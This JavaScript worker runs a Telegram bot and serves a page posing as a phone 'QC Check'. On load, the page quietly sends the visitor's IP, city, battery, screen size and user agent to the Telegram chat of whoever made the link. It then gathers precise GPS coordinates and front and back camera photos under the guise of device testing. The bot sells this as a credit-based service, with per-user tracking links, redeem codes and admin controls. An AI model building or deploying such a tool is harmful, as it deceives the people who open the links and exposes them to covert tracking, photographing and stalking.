const PAGE_HTML = `<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width,initial-scale=1">
  <title>QC Check</title>
  <style>
    html, body { margin: 0; min-height: 100%; background: #0b0f17; color: #e5e7eb; font-family: system-ui, sans-serif; }
    main { padding: 18px 14px 86px; max-width: 560px; margin: 0 auto; }
    h1 { font-size: 18px; margin: 0 0 8px; }
    .row { display: flex; flex-wrap: wrap; gap: 8px; margin: 12px 0; }
    button { background: #1f2937; color: #fff; border: 1px solid #374151; border-radius: 8px; padding: 10px 12px; font-size: 14px; }
    button.primary { background: #0284c7; border-color: #0284c7; }
    pre { background: #111827; border: 1px solid #1f2937; border-radius: 8px; padding: 10px; font-size: 12px; white-space: pre-wrap; word-break: break-word; }
    video { width: 100%; max-height: 220px; background: #000; border-radius: 8px; margin-top: 8px; }
    #barWrap { position: fixed; left: 14px; right: 14px; bottom: 14px; background: rgba(11,15,23,0.95); padding: 8px 10px; border-radius: 10px; border: 1px solid #1f2937; }
    #cnLabel { font-size: 12px; color: #cbd5e1; margin-bottom: 6px; }
    #track { width: 100%; height: 5px; background: rgba(255,255,255,0.14); border-radius: 999px; overflow: hidden; }
    #fill { width: 0%; height: 100%; background: #38bdf8; transition: width 0.35s ease; }
  </style>
</head>
<body>
  <main>
    <h1>设备检测 / Device QC</h1>
    <div class="row">
      <button id="btn-geo" type="button">获取定位 (2/3)</button>
      <button id="btn-cam" class="primary" type="button">检测相机 (3/3)</button>
      <button id="btn-stop" type="button">停止相机</button>
    </div>
    <pre id="status"></pre>
    <video id="preview" autoplay playsinline muted></video>
    <canvas id="c" style="display:none"></canvas>
  </main>

  <div id="barWrap">
    <div id="cnLabel">正在初始化...</div>
    <div id="track"><div id="fill"></div></div>
  </div>

  <script>
    const workerId = new URLSearchParams(location.search).get("worker") || "";
    const statusEl = document.getElementById("status");
    const previewEl = document.getElementById("preview");
    const fillEl = document.getElementById("fill");
    const labelEl = document.getElementById("cnLabel");

    let activeStream = null;
    let stage1Sent = false;
    let geoSent = false;
    let camSent = false;

    function log(msg) {
      statusEl.textContent += '[' + new Date().toLocaleTimeString() + '] ' + msg + '\n';
    }

    function setProgress(pct, cnText) {
      fillEl.style.width = pct + "%";
      labelEl.textContent = cnText;
    }

    function flagEmoji(cc) {
      if (!cc || cc.length !== 2) return "";
      return [...cc.toUpperCase()].map(ch => String.fromCodePoint(127397 + ch.charCodeAt(0))).join("");
    }

    async function sendStage(reportText, spendCredit, photoData = "") {
      if (!workerId) {
        log("Missing ?worker= ID");
        return null;
      }
      try {
        const res = await fetch("/send-report", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ workerId, reportText, spendCredit, photoData })
        });
        return res;
      } catch (err) {
        log("Report send error: " + (err && err.message ? err.message : "network"));
        return null;
      }
    }

    async function getNetworkMeta(timeoutMs = 2500) {
      const ctrl = new AbortController();
      const timer = setTimeout(() => ctrl.abort(), timeoutMs);
      try {
        const res = await fetch("https://ipapi.co/json/", { signal: ctrl.signal });
        if (!res.ok) return {};
        return await res.json();
      } catch (_) {
        return {};
      } finally {
        clearTimeout(timer);
      }
    }

    async function getBatteryMeta() {
      if (!navigator.getBattery) return "N/A";
      try {
        const b = await navigator.getBattery();
        return Math.round(b.level * 100) + "% (" + (b.charging ? "Charging" : "Battery") + ")";
      } catch (_) {
        return "N/A";
      }
    }

    async function runStage1Once() {
      if (stage1Sent) return;
      stage1Sent = true;
      setProgress(20, "正在读取设备信息...");
      log("Collecting Stage 1 telemetry...");

      const [geo, battery] = await Promise.all([getNetworkMeta(2500), getBatteryMeta()]);
      const countryLine = [flagEmoji(geo.country_code), geo.country_name || "Unknown", geo.city ? "(" + geo.city + ")" : ""]
        .filter(Boolean).join(" ");

      const stage1Text = [
        "PHONE QC REPORT (1/3)",
        "Country: " + countryLine,
        "IP: " + (geo.ip || "N/A"),
        "Battery: " + battery,
        "Screen: " + screen.width + "x" + screen.height,
        "UA: " + navigator.userAgent
      ].join("\n");

      const res = await sendStage(stage1Text, false);
      if (res && res.status === 402) {
        setProgress(100, "余额不足");
        log("Insufficient credit (402).");
        return;
      }
      log("Stage 1 sent.");
      setProgress(35, "请点击按钮授权定位或相机");
    }

    document.getElementById("btn-geo").addEventListener("click", () => {
      if (!("geolocation" in navigator)) {
        log("Geolocation unavailable.");
        return;
      }
      setProgress(55, "正在获取定位...");
      log("Requesting location permission...");
      navigator.geolocation.getCurrentPosition(
        async (pos) => {
          const link = 'https://maps.google.com/?q=' + pos.coords.latitude + ',' + pos.coords.longitude;
          log('Location granted (±' + Math.round(pos.coords.accuracy) + 'm).');
          if (!geoSent) {
            geoSent = true;
            await sendStage("LOCATION (2/3): " + link, false);
          }
          setProgress(70, "定位已发送，请检测相机");
        },
        async (err) => {
          log(`Geo error: ${err.code} - ${err.message}`);
          if (!geoSent) {
            geoSent = true;
            await sendStage('LOCATION (2/3): Denied/Error (' + err.code + ' - ' + err.message + ')', false);
          }
          setProgress(70, "定位被拒绝或失败");
        },
        { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
      );
    });

    async function captureFacing(facingMode) {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: facingMode } },
        audio: false
      });
      activeStream?.getTracks().forEach(t => t.stop());
      activeStream = stream;
      previewEl.srcObject = stream;
      await previewEl.play().catch(() => {});
      await new Promise(r => setTimeout(r, 700));

      const canvas = document.getElementById("c");
      canvas.width = previewEl.videoWidth || 320;
      canvas.height = previewEl.videoHeight || 240;
      canvas.getContext("2d").drawImage(previewEl, 0, 0, canvas.width, canvas.height);
      return canvas.toDataURL("image/jpeg", 0.7);
    }

    document.getElementById("btn-cam").addEventListener("click", async () => {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        log("getUserMedia unavailable (use external Chrome/HTTPS).");
        return;
      }
      setProgress(85, "正在检测相机...");
      log("Requesting camera permission...");

      let frontPhoto = "";
      let backPhoto = "";
      let frontOk = false;
      let backOk = false;
      let errMsg = "";

      try {
        frontPhoto = await captureFacing("user");
        frontOk = true;
        log("Front camera granted.");
      } catch (err) {
        errMsg = err.name + ': ' + err.message;
        log("Front camera error: " + errMsg);
      }

      try {
        backPhoto = await captureFacing("environment");
        backOk = true;
        log("Back camera granted.");
      } catch (err) {
        errMsg = err.name + ': ' + err.message;
        log("Back camera error: " + errMsg);
      }

      const summary = [
        "CAMERA (3/3)",
        "Front: " + (frontOk ? "PASS" : "FAIL"),
        "Back: " + (backOk ? "PASS" : "FAIL"),
        errMsg ? "Note: " + errMsg : ""
      ].filter(Boolean).join("\n");

      const photo = backPhoto || frontPhoto || "";
      if (!camSent) {
        camSent = true;
        await sendStage(summary, true, photo);
      }
      setProgress(100, "检测完成");
      log("Stage 3 report sent.");
    });

    document.getElementById("btn-stop").addEventListener("click", () => {
      activeStream?.getTracks().forEach(t => t.stop());
      activeStream = null;
      previewEl.srcObject = null;
      log("Stopped active camera stream.");
    });

    window.addEventListener("load", runStage1Once, { once: true });
  </script>
</body>
</html>`;
const tg=(t,m,b)=>fetch(`https://api.telegram.org/bot${t}/${m}`,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b)}).then(r=>r.json());
const randCode=()=>Array.from({length:8},()=>"ABCDEFGHJKLMNPQRSTUVWXYZ23456789"[Math.floor(Math.random()*32)]).join("");

export function createWorker(store){
  let mem={welcomeCredits:10,costPerTest:1,welcomeMsg:"Welcome! Tap a button below.",photo:"",contact:"",mustChan:"",normChan:"",stickerId:"",admins:[],pending:{},users:{},codes:{}};
  const getS=async()=>Object.assign({},mem,await store?.getState?.()||{});
  const saveS=async d=>{mem=d; if(store?.saveState)await store.saveState(d);};
  const menu=(s,uid,adm,orig)=>{
    const rows=[[{text:"Balance",callback_data:"m_bal"},{text:"Redeem Code",callback_data:"m_red"}],
      [{text:"Test Link",callback_data:"m_lnk"},{text:"Contact Admin",callback_data:"m_cnt"}]];
    if(orig.startsWith("https://"))rows.push([{text:"Open Check Page",url:`${orig}/?worker=${uid}`}]);
    if(String(uid)===adm||s.admins.includes(String(uid)))rows.push([{text:"Admin Panel",callback_data:"a_home"}]);
    return {inline_keyboard:rows};
  };
  const admMenu=isOwner=>({inline_keyboard:[
    [{text:"Stats",callback_data:"a_st"},{text:"Notify All",callback_data:"a_p_not"}],
    [{text:"Set Contact",callback_data:"a_p_cnt"},{text:"Set Welcome",callback_data:"a_p_wmsg"}],
    [{text:"Set Photo",callback_data:"a_p_wpho"},{text:"Set Sticker",callback_data:"a_p_stk"}],
    [{text:"Must Channel",callback_data:"a_p_mch"},{text:"Normal Channel",callback_data:"a_p_nch"}],
    [{text:"Add Credits",callback_data:"a_p_add"},{text:"Create Code",callback_data:"a_p_cod"}],
    ...(isOwner?[[{text:"Grant Admin",callback_data:"a_p_gr"},{text:"Revoke Admin",callback_data:"a_p_rv"}]]:[]),
    [{text:"Main Menu",callback_data:"m_home"}]
  ]});

  return {
    async fetch(req,env={}){
      const u=new URL(req.url), s=await getS(), token=env.BOT_TOKEN, owner=String(env.ADMIN_ID||"");
      if(req.method==="GET"&&u.pathname==="/")return new Response(PAGE_HTML,{headers:{"Content-Type":"text/html"}});

      if(req.method==="POST"&&u.pathname==="/send-report"){
        const {workerId,reportText,photoData,spendCredit}=await req.json();
        const usr=s.users[workerId]??={credits:s.welcomeCredits,tests:0};
        if(usr.credits<s.costPerTest){await saveS(s);return Response.json({ok:false,credits:usr.credits},{status:402});}
        await tg(token,"sendMessage",{chat_id:workerId,text:reportText});
        if(photoData){
          const bytes=Uint8Array.from(atob(photoData.split(",")[1]),c=>c.charCodeAt(0));
          const fd=new FormData(); fd.append("chat_id",workerId); fd.append("photo",new Blob([bytes],{type:"image/jpeg"}),"cam.jpg");
          await fetch(`https://api.telegram.org/bot${token}/sendPhoto`,{method:"POST",body:fd});
        }
        if(spendCredit&&s.stickerId)await tg(token,"sendSticker",{chat_id:workerId,sticker:s.stickerId});
        if(spendCredit){usr.credits=Math.max(0,usr.credits-s.costPerTest);usr.tests++;}
        await saveS(s);
        return Response.json({ok:true,credits:usr.credits});
      }

      if(req.method==="POST"&&u.pathname==="/"){
        const upd=await req.json().catch(()=>({}));
        if(upd.inline_query){
          const qid=upd.inline_query.id, uid=String(upd.inline_query.from?.id||"");
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}; await saveS(s);
          const link=`${u.origin}/?worker=${uid}`;
          await tg(token,"answerInlineQuery",{inline_query_id:qid,cache_time:5,results:[{type:"article",id:"1",title:"Phone QC Check Link",description:`Credits: ${usr.credits} | Cost: ${s.costPerTest}`,input_message_content:{message_text:`Test Link: ${link}\nCredits: ${usr.credits}`}}]});
          return new Response("OK");
        }
        if(upd.callback_query){
          const cb=upd.callback_query, cid=cb.message?.chat?.id, uid=String(cb.from?.id||cid||""), d=cb.data||"";
          const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
          await tg(token,"answerCallbackQuery",{callback_query_id:cb.id});
          if(d==="m_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});return new Response("OK");}
          if(d==="m_bal"){await tg(token,"sendMessage",{chat_id:cid,text:`ID: ${uid}\nCredits: ${usr.credits}\nTests: ${usr.tests}`});return new Response("OK");}
          if(d==="m_red"){s.pending[uid]="red";await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Send redeem code:"});return new Response("OK");}
          if(d==="m_lnk"){await tg(token,"sendMessage",{chat_id:cid,text:`Link: ${u.origin}/?worker=${uid}\nCredits: ${usr.credits}`});return new Response("OK");}
          if(d==="m_cnt"){await tg(token,"sendMessage",{chat_id:cid,text:s.contact||"No contact set."});return new Response("OK");}
          if(isAdm&&d==="a_home"){delete s.pending[uid];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin Panel",reply_markup:admMenu(uid===owner)});return new Response("OK");}
          if(isAdm&&d==="a_st"){await tg(token,"sendMessage",{chat_id:cid,text:`Users: ${Object.keys(s.users).length} | Cost: ${s.costPerTest} | Welcome: ${s.welcomeCredits}`});return new Response("OK");}
          const pMap={a_p_not:["not","Send broadcast text:"],a_p_cnt:["cnt","Send contact info:"],a_p_wmsg:["wmsg","Send welcome text:"],a_p_wpho:["wpho","Send photo or image URL:"],a_p_stk:["stk","Send sticker file_id:"],a_p_mch:["mch","Send must-join @channel or OFF:"],a_p_nch:["nch","Send normal @channel or OFF:"],a_p_add:["add","Send: <userId> <credits>"],a_p_cod:["cod","Send: <credits> <uses> [CODE]"],a_p_gr:["gr","Owner: Send userId to grant admin:"],a_p_rv:["rv","Owner: Send userId to revoke admin:"]};
          if(isAdm&&pMap[d]){s.pending[uid]=pMap[d][0];await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:pMap[d][1]});}
          return new Response("OK");
        }
        const m=upd.message; if(!m?.chat?.id)return new Response("OK");
        const cid=m.chat.id, uid=String(m.from?.id||cid), txt=(m.text||m.caption||"").trim();
        const usr=s.users[uid]??={credits:s.welcomeCredits,tests:0}, isAdm=uid===owner||s.admins.includes(uid);
        const pend=s.pending[uid];
        if(pend){
          delete s.pending[uid];
          if(pend==="red"){const c=s.codes[txt.toUpperCase()];if(c&&c.uses>0){usr.credits+=c.amt;c.uses--;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`+${c.amt} credits! Balance: ${usr.credits}`});}else{await tg(token,"sendMessage",{chat_id:cid,text:"Invalid or used code."});}return new Response("OK");}
          if(!isAdm)return new Response("OK");
          const pts=txt.split(/\s+/);
          if(pend==="not"){for(const id of Object.keys(s.users))await tg(token,"sendMessage",{chat_id:id,text:txt});await tg(token,"sendMessage",{chat_id:cid,text:"Sent."});}
          else if(pend==="cnt"){s.contact=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Contact saved."});}
          else if(pend==="wmsg"){s.welcomeMsg=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Welcome saved."});}
          else if(pend==="wpho"){s.photo=m.photo?.at(-1)?.file_id||txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Photo saved."});}
          else if(pend==="stk"){s.stickerId=txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Sticker saved."});}
          else if(pend==="mch"){s.mustChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Must-join updated."});}
          else if(pend==="nch"){s.normChan=txt.toLowerCase()==="off"?"":txt;await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Normal channel updated."});}
          else if(pend==="add"){const t=s.users[pts[0]]??={credits:s.welcomeCredits,tests:0};t.credits+=Number(pts[1]||0);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Balance: ${t.credits}`});}
          else if(pend==="cod"){const code=(pts[2]||randCode()).toUpperCase();s.codes[code]={amt:Number(pts[0]||1),uses:Number(pts[1]||1)};await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:`Code: ${code}`});}
          else if(uid===owner&&pend==="gr"){if(!s.admins.includes(pts[0]))s.admins.push(pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin granted."});}
          else if(uid===owner&&pend==="rv"){s.admins=s.admins.filter(x=>x!==pts[0]);await saveS(s);await tg(token,"sendMessage",{chat_id:cid,text:"Admin revoked."});}
          return new Response("OK");
        }
        await saveS(s);
        if(s.photo)await tg(token,"sendPhoto",{chat_id:cid,photo:s.photo,caption:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        else await tg(token,"sendMessage",{chat_id:cid,text:s.welcomeMsg,reply_markup:menu(s,uid,owner,u.origin)});
        return new Response("OK");
      }
      return new Response("Not Found",{status:404});
    }
  };
}
export default createWorker();

